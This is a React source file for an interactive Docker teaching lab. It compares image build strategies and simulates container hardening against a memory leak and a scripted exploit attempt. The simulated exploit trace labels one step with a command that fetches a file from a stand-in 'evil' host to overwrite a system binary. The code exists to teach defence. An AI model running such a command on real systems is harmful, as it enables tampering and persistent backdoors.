import { useEffect, useRef, useState } from 'react';
import { AnimatePresence, motion } from 'framer-motion';
import {
  AlertTriangle,
  Bug,
  CheckCircle2,
  Flame,
  Layers,
  Lock,
  Shield,
  ShieldAlert,
  ShieldCheck,
  Skull,
  Sparkles,
  Unlock,
} from 'lucide-react';
import { InteractiveLab } from '../../components/LearningBlocks';

type LabTab = 'shrinker' | 'hardening';
type BuildStrategy = 'single' | 'alpine' | 'distroless';

interface ImageLayerSlice {
  label: string;
  mb: number;
  color: string;
  discarded?: boolean;
}

const STRATEGIES: Record<
  BuildStrategy,
  {
    name: string;
    tag: string;
    totalMb: number;
    cves: number;
    pullSec: string;
    shellPresent: boolean;
    summary: string;
    layers: ImageLayerSlice[];
    snippet: string;
  }
> = {
  single: {
    name: 'Single-Stage (node:20)',
    tag: 'FROM node:20',
    totalMb: 1120,
    cves: 47,
    pullSec: '89.6s',
    shellPresent: true,
    summary:
      'Ships an entire Debian OS, GCC compilers, Python, git, bash, TypeScript devDependencies, and raw source files straight to production.',
    layers: [
      { label: 'Debian OS + GCC/Python/git', mb: 740, color: 'bg-rose-500' },
      { label: 'Node.js 20 Runtime', mb: 135, color: 'bg-amber-500' },
      { label: 'devDependencies + tsc + npm cache', mb: 215, color: 'bg-orange-400' },
      { label: 'Compiled App (dist/)', mb: 30, color: 'bg-sky-500' },
    ],
    snippet: `FROM node:20\nWORKDIR /app\nCOPY . .\nRUN npm install && npm run build\nCMD ["node", "dist/server.js"]`,
  },
  alpine: {
    name: 'Alpine Base (node:20-alpine)',
    tag: 'FROM node:20-alpine',
    totalMb: 185,
    cves: 6,
    pullSec: '14.8s',
    shellPresent: true,
    summary:
      'Swaps Debian for minimal Alpine Linux (musl libc), slashing 83% of the bloat — but a single stage still leaves build tools & dev packages behind.',
    layers: [
      { label: 'Alpine Linux + apk + sh', mb: 12, color: 'bg-amber-500' },
      { label: 'Node.js 20 Runtime', mb: 114, color: 'bg-sky-500' },
      { label: 'Build deps & npm cache', mb: 47, color: 'bg-orange-400' },
      { label: 'Compiled App (dist/)', mb: 12, color: 'bg-emerald-500' },
    ],
    snippet: `FROM node:20-alpine\nWORKDIR /app\nCOPY package*.json ./\nRUN npm ci\nCOPY . .\nRUN npm run build\nCMD ["node", "dist/server.js"]`,
  },
  distroless: {
    name: 'Multi-Stage + Distroless',
    tag: 'gcr.io/distroless/nodejs20',
    totalMb: 42,
    cves: 0,
    pullSec: '3.4s',
    shellPresent: false,
    summary:
      'Stage 1 compiles TypeScript and is THROWN AWAY. Stage 2 copies ONLY compiled JS + prod deps into a shell-less, package-manager-free Distroless image!',
    layers: [
      { label: 'Stage 1 Builder (DISCARDED)', mb: 0, color: 'bg-slate-400', discarded: true },
      { label: 'Distroless Minimal Runtime (no sh/apt)', mb: 30, color: 'bg-emerald-500' },
      { label: 'Compiled dist/ + prod deps only', mb: 12, color: 'bg-sky-500' },
    ],
    snippet: `# Stage 1: Build (discarded!)\nFROM node:20-alpine AS builder\nWORKDIR /app\nCOPY package*.json ./\nRUN npm ci\nCOPY . .\nRUN npm run build && npm prune --omit=dev\n\n# Stage 2: Tiny Production Image\nFROM gcr.io/distroless/nodejs20-debian12\nWORKDIR /app\nCOPY --from=builder /app/dist ./dist\nCOPY --from=builder /app/node_modules ./node_modules\nUSER nonroot\nCMD ["dist/server.js"]`,
  },
};

interface ExploitStepResult {
  action: string;
  blocked: boolean;
  detail: string;
}

export function LabMultistageHardening() {
  const [tab, setTab] = useState<LabTab>('shrinker');

  // Part A state
  const [strategy, setStrategy] = useState<BuildStrategy>('single');

  // Part B state
  const [memLimit, setMemLimit] = useState(true);
  const [readOnlyFs, setReadOnlyFs] = useState(true);
  const [nonRoot, setNonRoot] = useState(true);
  const [dropCaps, setDropCaps] = useState(true);

  const [leakRunning, setLeakRunning] = useState(false);
  const [appRamMb, setAppRamMb] = useState(48);
  const [leakOutcome, setLeakOutcome] = useState<'none' | 'oom_contained' | 'host_crash'>('none');
  const [exploitResults, setExploitResults] = useState<ExploitStepResult[] | null>(null);

  const intervalRef = useRef<number | null>(null);

  const stopLeakTimer = () => {
    if (intervalRef.current !== null) {
      window.clearInterval(intervalRef.current);
      intervalRef.current = null;
    }
  };

  useEffect(() => {
    return () => stopLeakTimer();
  }, []);

  const resetAll = () => {
    stopLeakTimer();
    setStrategy('single');
    setLeakRunning(false);
    setAppRamMb(48);
    setLeakOutcome('none');
    setExploitResults(null);
  };

  const triggerMemoryLeak = () => {
    stopLeakTimer();
    setExploitResults(null);
    setLeakOutcome('none');
    setAppRamMb(48);
    setLeakRunning(true);

    let current = 48;
    intervalRef.current = window.setInterval(() => {
      current += 34;
      if (memLimit && current >= 256) {
        setAppRamMb(256);
        setLeakRunning(false);
        setLeakOutcome('oom_contained');
        stopLeakTimer();
      } else if (!memLimit && current >= 768) {
        setAppRamMb(768);
        setLeakRunning(false);
        setLeakOutcome('host_crash');
        stopLeakTimer();
      } else {
        setAppRamMb(current);
      }
    }, 180);
  };

  const triggerExploit = () => {
    stopLeakTimer();
    setLeakRunning(false);
    setLeakOutcome('none');
    setAppRamMb(48);

    const results: ExploitStepResult[] = [
      {
        action: '1. Check privileges (`id`) & escalate to root',
        blocked: nonRoot,
        detail: nonRoot
          ? 'BLOCKED — Running as UID 10001 (nonroot). Cannot modify system files or read root secrets (EACCES).'
          : 'COMPROMISED — Running as UID 0 (root)! Attacker owns full container privileges.',
      },
      {
        action: '2. Overwrite binary (`curl evil.sh > /usr/bin/app`)',
        blocked: readOnlyFs || nonRoot,
        detail: readOnlyFs
          ? 'BLOCKED — Kernel returned EROFS: Read-only file system (--read-only prevented tampering).'
          : nonRoot
            ? 'BLOCKED — UID 10001 lacks write permission on /usr/bin (EACCES).'
            : 'COMPROMISED — Attacker persisted backdoor directly inside container root filesystem!',
      },
      {
        action: '3. Open raw packet sniffer (`CAP_NET_RAW`)',
        blocked: dropCaps,
        detail: dropCaps
          ? 'BLOCKED — Operation not permitted (EPERM). --cap-drop=ALL stripped all Linux kernel capabilities.'
          : 'COMPROMISED — Default Docker capabilities allowed raw network sniffing inside the container subnet!',
      },
    ];
    setExploitResults(results);
  };

  const strat = STRATEGIES[strategy];
  const savingsPct = Math.round((1 - strat.totalMb / STRATEGIES.single.totalMb) * 1000) / 10;

  const generatedCmd = [
    'docker run -d',
    memLimit ? '--memory=256m --cpus=0.5' : '',
    readOnlyFs ? '--read-only --tmpfs /tmp' : '',
    nonRoot ? '--user 10001:10001' : '',
    dropCaps ? '--cap-drop=ALL --security-opt no-new-privileges' : '',
    'my-org/api:distroless',
  ]
    .filter(Boolean)
    .join(' \\\n  ');

  const allBlocked = exploitResults ? exploitResults.every((r) => r.blocked) : false;

  return (
    <InteractiveLab
      title="Multi-Stage Build Size Shrinker & Production Hardening Lab"
      subtitle="Part A shrinks an image from 1,120 MB down to 42 MB. Part B lets you toggle cgroups & security flags, then fire live memory leaks and exploit attempts!"
      badge="Lab 06 · Production Mastery"
      onReset={resetAll}
      controls={
        <div className="inline-flex rounded-lg border border-zinc-200 dark:border-slate-700 bg-white dark:bg-slate-800 p-0.5 text-xs">
          <button
            type="button"
            onClick={() => setTab('shrinker')}
            className={`rounded-md px-2.5 py-1 font-semibold transition cursor-pointer ${
              tab === 'shrinker'
                ? 'bg-sky-600 text-white'
                : 'text-slate-600 dark:text-slate-300 hover:text-slate-900 dark:hover:text-white'
            }`}
          >
            Part A: Size Shrinker
          </button>
          <button
            type="button"
            onClick={() => setTab('hardening')}
            className={`rounded-md px-2.5 py-1 font-semibold transition cursor-pointer ${
              tab === 'hardening'
                ? 'bg-violet-600 text-white'
                : 'text-slate-600 dark:text-slate-300 hover:text-slate-900 dark:hover:text-white'
            }`}
          >
            Part B: Hardening &amp; cgroups
          </button>
        </div>
      }
    >
      {tab === 'shrinker' ? (
        <div>
          {/* Strategy Toggle Cards */}
          <div className="grid grid-cols-1 sm:grid-cols-3 gap-2.5 mb-5">
            {(['single', 'alpine', 'distroless'] as BuildStrategy[]).map((key) => {
              const item = STRATEGIES[key];
              const active = strategy === key;
              return (
                <button
                  key={key}
                  type="button"
                  onClick={() => setStrategy(key)}
                  className={`rounded-xl border p-3.5 text-left transition cursor-pointer ${
                    active
                      ? key === 'single'
                        ? 'border-rose-500 bg-rose-500/10 ring-2 ring-rose-500/20'
                        : key === 'alpine'
                          ? 'border-amber-500 bg-amber-500/10 ring-2 ring-amber-500/20'
                          : 'border-emerald-500 bg-emerald-500/10 ring-2 ring-emerald-500/20'
                      : 'border-zinc-200 dark:border-slate-800 bg-white dark:bg-slate-900 hover:border-zinc-300 dark:hover:border-slate-700'
                  }`}
                >
                  <div className="flex items-center justify-between gap-2">
                    <span className="text-xs font-bold text-slate-900 dark:text-white">
                      {item.name}
                    </span>
                  </div>
                  <div className="mt-2 flex items-baseline gap-2">
                    <span
                      className={`font-mono text-xl font-extrabold ${
                        key === 'single'
                          ? 'text-rose-600 dark:text-rose-400'
                          : key === 'alpine'
                            ? 'text-amber-600 dark:text-amber-400'
                            : 'text-emerald-600 dark:text-emerald-400'
                      }`}
                    >
                      {item.totalMb.toLocaleString()} MB
                    </span>
                    <span className="font-mono text-[10.5px] text-slate-500 dark:text-slate-400">
                      · {item.cves} High CVEs
                    </span>
                  </div>
                </button>
              );
            })}
          </div>

          {/* Animated Proportional Image Bar + KPI Row */}
          <div className="rounded-2xl border border-zinc-200 dark:border-slate-800 bg-white dark:bg-slate-900 p-4 mb-4">
            <div className="flex flex-wrap items-center justify-between gap-2 mb-2.5">
              <div className="flex items-center gap-2">
                <Layers className="h-4 w-4 text-sky-500" />
                <span className="text-xs font-bold text-slate-900 dark:text-white">
                  Proportional Image Footprint (relative to 1,120 MB baseline)
                </span>
              </div>
              {savingsPct > 0 && (
                <span className="inline-flex items-center gap-1 rounded-full bg-emerald-500/15 px-2.5 py-0.5 font-mono text-[11px] font-bold text-emerald-700 dark:text-emerald-300">
                  <Sparkles className="h-3 w-3" />
                  {savingsPct}% smaller!
                </span>
              )}
            </div>

            {/* Proportional Outer Track */}
            <div className="h-9 w-full rounded-xl bg-zinc-100 dark:bg-slate-800/90 p-1 overflow-hidden">
              <motion.div
                className="h-full flex gap-1 rounded-lg overflow-hidden"
                animate={{
                  width: `${Math.max(7, (strat.totalMb / 1120) * 100)}%`,
                }}
                transition={{ type: 'spring', stiffness: 160, damping: 24 }}
              >
                {strat.layers
                  .filter((l) => !l.discarded)
                  .map((slice) => (
                    <motion.div
                      key={slice.label}
                      layout
                      className={`h-full ${slice.color} flex items-center justify-center px-1 text-[10px] font-mono font-bold text-white truncate`}
                      style={{ flexGrow: slice.mb }}
                      title={`${slice.label}: ${slice.mb} MB`}
                    >
                      {slice.mb >= 25 ? `${slice.mb}MB` : ''}
                    </motion.div>
                  ))}
              </motion.div>
            </div>

            {/* Layer Legend */}
            <div className="mt-3 flex flex-wrap gap-2">
              {strat.layers.map((slice) => (
                <span
                  key={slice.label}
                  className={`inline-flex items-center gap-1.5 rounded-lg border px-2 py-1 text-[11px] ${
                    slice.discarded
                      ? 'border-dashed border-slate-300 dark:border-slate-700 text-slate-400 line-through'
                      : 'border-zinc-200 dark:border-slate-800 bg-zinc-50 dark:bg-slate-950/60 text-slate-700 dark:text-slate-300'
                  }`}
                >
                  <span className={`h-2.5 w-2.5 rounded-xs ${slice.color}`} />
                  <span>{slice.label}</span>
                  {!slice.discarded && (
                    <strong className="font-mono text-slate-900 dark:text-white">
                      {slice.mb} MB
                    </strong>
                  )}
                </span>
              ))}
            </div>

            {/* Metrics Strip */}
            <div className="mt-4 grid grid-cols-3 gap-3 border-t border-zinc-100 dark:border-slate-800 pt-3.5 text-center">
              <div className="rounded-xl bg-zinc-50 dark:bg-slate-950/70 p-2.5">
                <div className="text-[10px] font-mono uppercase text-slate-400">
                  Pull Time (100 Mbps)
                </div>
                <div className="font-mono text-base font-extrabold text-slate-900 dark:text-white mt-0.5">
                  {strat.pullSec}
                </div>
              </div>
              <div className="rounded-xl bg-zinc-50 dark:bg-slate-950/70 p-2.5">
                <div className="text-[10px] font-mono uppercase text-slate-400">
                  Known High CVEs
                </div>
                <div
                  className={`font-mono text-base font-extrabold mt-0.5 ${
                    strat.cves === 0
                      ? 'text-emerald-600 dark:text-emerald-400'
                      : strat.cves < 10
                        ? 'text-amber-600 dark:text-amber-400'
                        : 'text-rose-600 dark:text-rose-400'
                  }`}
                >
                  {strat.cves}
                </div>
              </div>
              <div className="rounded-xl bg-zinc-50 dark:bg-slate-950/70 p-2.5">
                <div className="text-[10px] font-mono uppercase text-slate-400">
                  Interactive Shell (/bin/sh)
                </div>
                <div
                  className={`font-mono text-sm font-extrabold mt-1 ${
                    strat.shellPresent
                      ? 'text-amber-600 dark:text-amber-400'
                      : 'text-emerald-600 dark:text-emerald-400'
                  }`}
                >
                  {strat.shellPresent ? 'Present (Risk)' : 'Removed ✓'}
                </div>
              </div>
            </div>
          </div>

          {/* Side-by-side Explanation + Dockerfile Preview */}
          <div className="grid grid-cols-1 lg:grid-cols-12 gap-4 items-stretch">
            <div className="lg:col-span-5 rounded-xl border border-zinc-200 dark:border-slate-800 bg-white dark:bg-slate-900 p-4 flex flex-col justify-between">
              <div>
                <div className="text-xs font-bold text-slate-900 dark:text-white mb-1.5">
                  Why {strat.name} matters
                </div>
                <p className="text-xs leading-relaxed text-slate-600 dark:text-slate-300">
                  {strat.summary}
                </p>
              </div>
              <button
                type="button"
                onClick={() => setTab('hardening')}
                className="mt-4 inline-flex items-center justify-center gap-1.5 rounded-lg bg-violet-600 hover:bg-violet-500 px-3 py-2 text-xs font-bold text-white transition cursor-pointer"
              >
                <Shield className="h-3.5 w-3.5" />
                Next: Test Hardening &amp; cgroups in Part B →
              </button>
            </div>

            <div className="lg:col-span-7 rounded-xl border border-slate-800 bg-[#0d1117] p-3.5 font-mono text-xs text-slate-200 overflow-x-auto">
              <div className="text-[10px] uppercase tracking-wider text-slate-400 mb-2">
                Generated Dockerfile ({strat.tag})
              </div>
              <pre className="leading-5">
                <code>{strat.snippet}</code>
              </pre>
            </div>
          </div>
        </div>
      ) : (
        /* PART B: Hardening & cgroups v2 Simulator */
        <div>
          {/* Security & cgroup Toggles */}
          <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-2.5 mb-4">
            {[
              {
                key: 'mem',
                flag: '--memory=256m',
                desc: 'cgroup v2 hard RAM ceiling',
                active: memLimit,
                toggle: () => setMemLimit((v) => !v),
              },
              {
                key: 'ro',
                flag: '--read-only',
                desc: 'Immutable root filesystem',
                active: readOnlyFs,
                toggle: () => setReadOnlyFs((v) => !v),
              },
              {
                key: 'user',
                flag: 'USER nonroot',
                desc: 'Run as UID 10001 (not root)',
                active: nonRoot,
                toggle: () => setNonRoot((v) => !v),
              },
              {
                key: 'caps',
                flag: '--cap-drop=ALL',
                desc: 'Drop Linux kernel capabilities',
                active: dropCaps,
                toggle: () => setDropCaps((v) => !v),
              },
            ].map((item) => (
              <button
                key={item.key}
                type="button"
                onClick={item.toggle}
                className={`rounded-xl border p-3 text-left transition cursor-pointer ${
                  item.active
                    ? 'border-emerald-500 bg-emerald-500/10 ring-1 ring-emerald-500/25'
                    : 'border-rose-300 dark:border-rose-800/70 bg-rose-50/50 dark:bg-rose-950/20'
                }`}
              >
                <div className="flex items-center justify-between gap-2">
                  <code className="font-mono text-xs font-bold text-slate-900 dark:text-white">
                    {item.flag}
                  </code>
                  {item.active ? (
                    <Lock className="h-3.5 w-3.5 text-emerald-500 shrink-0" />
                  ) : (
                    <Unlock className="h-3.5 w-3.5 text-rose-500 shrink-0" />
                  )}
                </div>
                <div className="mt-1 text-[11px] text-slate-500 dark:text-slate-400">
                  {item.desc}
                </div>
                <div
                  className={`mt-1.5 font-mono text-[10px] font-bold ${
                    item.active
                      ? 'text-emerald-700 dark:text-emerald-300'
                      : 'text-rose-600 dark:text-rose-400'
                  }`}
                >
                  {item.active ? 'ENABLED ✓' : 'DISABLED (VULNERABLE)'}
                </div>
              </button>
            ))}
          </div>

          {/* Live Command Bar + Attack Triggers */}
          <div className="mb-4 grid grid-cols-1 lg:grid-cols-12 gap-3 items-stretch">
            <div className="lg:col-span-7 rounded-xl border border-slate-800 bg-[#0d1117] p-3 font-mono text-[11.5px] text-sky-300 overflow-x-auto flex items-center">
              <pre className="leading-5">
                <code>$ {generatedCmd}</code>
              </pre>
            </div>
            <div className="lg:col-span-5 flex flex-col justify-center gap-2">
              <button
                type="button"
                onClick={triggerMemoryLeak}
                disabled={leakRunning}
                className="inline-flex items-center justify-center gap-2 rounded-xl bg-amber-600 hover:bg-amber-500 disabled:opacity-50 px-4 py-2.5 text-xs font-bold text-white shadow-sm transition cursor-pointer"
              >
                <Flame className="h-4 w-4" />
                {leakRunning ? 'Leaking RAM...' : 'Trigger Memory Leak'}
              </button>
              <button
                type="button"
                onClick={triggerExploit}
                disabled={leakRunning}
                className="inline-flex items-center justify-center gap-2 rounded-xl bg-rose-600 hover:bg-rose-500 disabled:opacity-50 px-4 py-2.5 text-xs font-bold text-white shadow-sm transition cursor-pointer"
              >
                <Bug className="h-4 w-4" />
                Trigger Exploit Attempt (Filesystem Tampering)
              </button>
            </div>
          </div>

          {/* Live cgroup Memory Pressure + Neighbor Isolation Visualization */}
          <div className="rounded-2xl border border-zinc-200 dark:border-slate-800 bg-white dark:bg-slate-900 p-4">
            <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
              {/* Leaking App Container */}
              <div
                className={`rounded-xl border p-3.5 transition-colors ${
                  leakOutcome === 'oom_contained'
                    ? 'border-amber-500 bg-amber-50/70 dark:bg-amber-950/30'
                    : leakOutcome === 'host_crash'
                      ? 'border-rose-500 bg-rose-50/80 dark:bg-rose-950/40'
                      : 'border-zinc-200 dark:border-slate-800 bg-zinc-50/60 dark:bg-slate-950/60'
                }`}
              >
                <div className="flex items-center justify-between mb-2">
                  <span className="font-mono text-xs font-bold text-slate-900 dark:text-white">
                    Container: api-server
                  </span>
                  <span
                    className={`rounded-full px-2 py-0.5 font-mono text-[10px] font-bold ${
                      leakOutcome === 'oom_contained'
                        ? 'bg-amber-500/20 text-amber-800 dark:text-amber-300'
                        : leakOutcome === 'host_crash'
                          ? 'bg-rose-500/20 text-rose-700 dark:text-rose-300'
                          : 'bg-emerald-500/15 text-emerald-700 dark:text-emerald-300'
                    }`}
                  >
                    {leakOutcome === 'oom_contained'
                      ? 'OOMKilled (Exit 137)'
                      : leakOutcome === 'host_crash'
                        ? 'HOST EXHAUSTED!'
                        : 'RUNNING'}
                  </span>
                </div>

                {/* RAM gauge with 256MB cgroup ceiling line */}
                <div className="flex justify-between font-mono text-[11px] text-slate-600 dark:text-slate-300 mb-1">
                  <span>RAM Usage: {appRamMb} MB</span>
                  <span>Limit: {memLimit ? '256 MB (cgroup v2)' : 'UNLIMITED ⚠️'}</span>
                </div>
                <div className="relative h-4 w-full rounded-full bg-zinc-200 dark:bg-slate-800 overflow-hidden">
                  <motion.div
                    className={`h-full rounded-full ${
                      appRamMb >= 256
                        ? memLimit
                          ? 'bg-amber-500'
                          : 'bg-rose-600'
                        : 'bg-sky-500'
                    }`}
                    animate={{ width: `${Math.min(100, (appRamMb / 768) * 100)}%` }}
                    transition={{ duration: 0.16 }}
                  />
                  {memLimit && (
                    <div
                      className="absolute top-0 bottom-0 w-0.5 bg-slate-900 dark:bg-white z-10"
                      style={{ left: `${(256 / 768) * 100}%` }}
                      title="256 MB cgroup ceiling"
                    />
                  )}
                </div>
                <div className="mt-1.5 text-[10.5px] text-slate-500 dark:text-slate-400">
                  {memLimit
                    ? 'Hard cgroup wall at 256 MB kills only this runaway container.'
                    : 'No cgroup cap! Container swallows all 768 MB of host RAM.'}
                </div>
              </div>

              {/* Neighboring Production Database Container */}
              <div
                className={`rounded-xl border p-3.5 transition-colors ${
                  leakOutcome === 'host_crash'
                    ? 'border-rose-500 bg-rose-50/80 dark:bg-rose-950/40'
                    : 'border-emerald-300 dark:border-emerald-800/70 bg-emerald-50/50 dark:bg-emerald-950/20'
                }`}
              >
                <div className="flex items-center justify-between mb-2">
                  <span className="font-mono text-xs font-bold text-slate-900 dark:text-white">
                    Neighbor: postgres-db (same host)
                  </span>
                  <span
                    className={`rounded-full px-2 py-0.5 font-mono text-[10px] font-bold ${
                      leakOutcome === 'host_crash'
                        ? 'bg-rose-500/20 text-rose-700 dark:text-rose-300'
                        : 'bg-emerald-500/20 text-emerald-700 dark:text-emerald-300'
                    }`}
                  >
                    {leakOutcome === 'host_crash' ? 'CRASHED (OOM) 💀' : 'HEALTHY ✓'}
                  </span>
                </div>
                <p className="text-xs leading-relaxed text-slate-600 dark:text-slate-300">
                  {leakOutcome === 'host_crash' ? (
                    <>
                      <strong className="text-rose-700 dark:text-rose-300">
                        Noisy-neighbor outage!
                      </strong>{' '}
                      Without <code className="font-mono">--memory=256m</code>, the leaking API
                      starved the Linux kernel and triggered the host OOM killer on your innocent
                      Postgres database!
                    </>
                  ) : leakOutcome === 'oom_contained' ? (
                    <>
                      <strong className="text-emerald-700 dark:text-emerald-300">
                        Blast radius contained!
                      </strong>{' '}
                      Linux <code className="font-mono">cgroups v2</code> cleanly OOM-killed only{' '}
                      <code className="font-mono">api-server</code> at 256 MB. Postgres kept
                      serving traffic with zero hiccups!
                    </>
                  ) : (
                    <>
                      Shares the same Linux host kernel as <code className="font-mono">api-server</code>.
                      Try toggling <code className="font-mono">--memory=256m</code> OFF vs ON and
                      firing a memory leak!
                    </>
                  )}
                </p>
              </div>
            </div>

            {/* Exploit Attempt Results */}
            <AnimatePresence>
              {exploitResults && (
                <motion.div
                  initial={{ opacity: 0, y: 8 }}
                  animate={{ opacity: 1, y: 0 }}
                  exit={{ opacity: 0 }}
                  className="mt-4 pt-4 border-t border-zinc-200 dark:border-slate-800"
                >
                  <div className="flex items-center justify-between gap-2 mb-2.5">
                    <div className="flex items-center gap-2 text-xs font-bold text-slate-900 dark:text-white">
                      {allBlocked ? (
                        <ShieldCheck className="h-4 w-4 text-emerald-500" />
                      ) : (
                        <ShieldAlert className="h-4 w-4 text-rose-500" />
                      )}
                      Exploit Simulation Trace
                    </div>
                    <span
                      className={`rounded-full px-2.5 py-0.5 font-mono text-[10.5px] font-bold ${
                        allBlocked
                          ? 'bg-emerald-500/15 text-emerald-700 dark:text-emerald-300'
                          : 'bg-rose-500/15 text-rose-700 dark:text-rose-300'
                      }`}
                    >
                      {allBlocked ? 'ALL ATTACKS BLOCKED ✓' : 'CONTAINER COMPROMISED ⚠️'}
                    </span>
                  </div>
                  <div className="space-y-2">
                    {exploitResults.map((res) => (
                      <div
                        key={res.action}
                        className={`rounded-xl border p-2.5 text-xs flex items-start gap-2.5 ${
                          res.blocked
                            ? 'border-emerald-200 dark:border-emerald-800/60 bg-emerald-50/70 dark:bg-emerald-950/25'
                            : 'border-rose-300 dark:border-rose-800/70 bg-rose-50/80 dark:bg-rose-950/35'
                        }`}
                      >
                        {res.blocked ? (
                          <CheckCircle2 className="h-4 w-4 text-emerald-500 shrink-0 mt-0.5" />
                        ) : (
                          <Skull className="h-4 w-4 text-rose-500 shrink-0 mt-0.5" />
                        )}
                        <div>
                          <div className="font-mono font-bold text-slate-900 dark:text-white">
                            {res.action}
                          </div>
                          <div
                            className={`mt-0.5 ${
                              res.blocked
                                ? 'text-emerald-800 dark:text-emerald-200'
                                : 'text-rose-800 dark:text-rose-200'
                            }`}
                          >
                            {res.detail}
                          </div>
                        </div>
                      </div>
                    ))}
                  </div>
                </motion.div>
              )}
            </AnimatePresence>

            {/* Quick Hint if flags are disabled */}
            {!memLimit && leakOutcome === 'host_crash' && (
              <div className="mt-3 flex items-center gap-2 text-xs text-amber-700 dark:text-amber-300">
                <AlertTriangle className="h-3.5 w-3.5 shrink-0" />
                <span>
                  Turn <strong>--memory=256m</strong> back ON and click Trigger Memory Leak again to watch cgroups contain the crash!
                </span>
              </div>
            )}
          </div>
        </div>
      )}
    </InteractiveLab>
  );
}
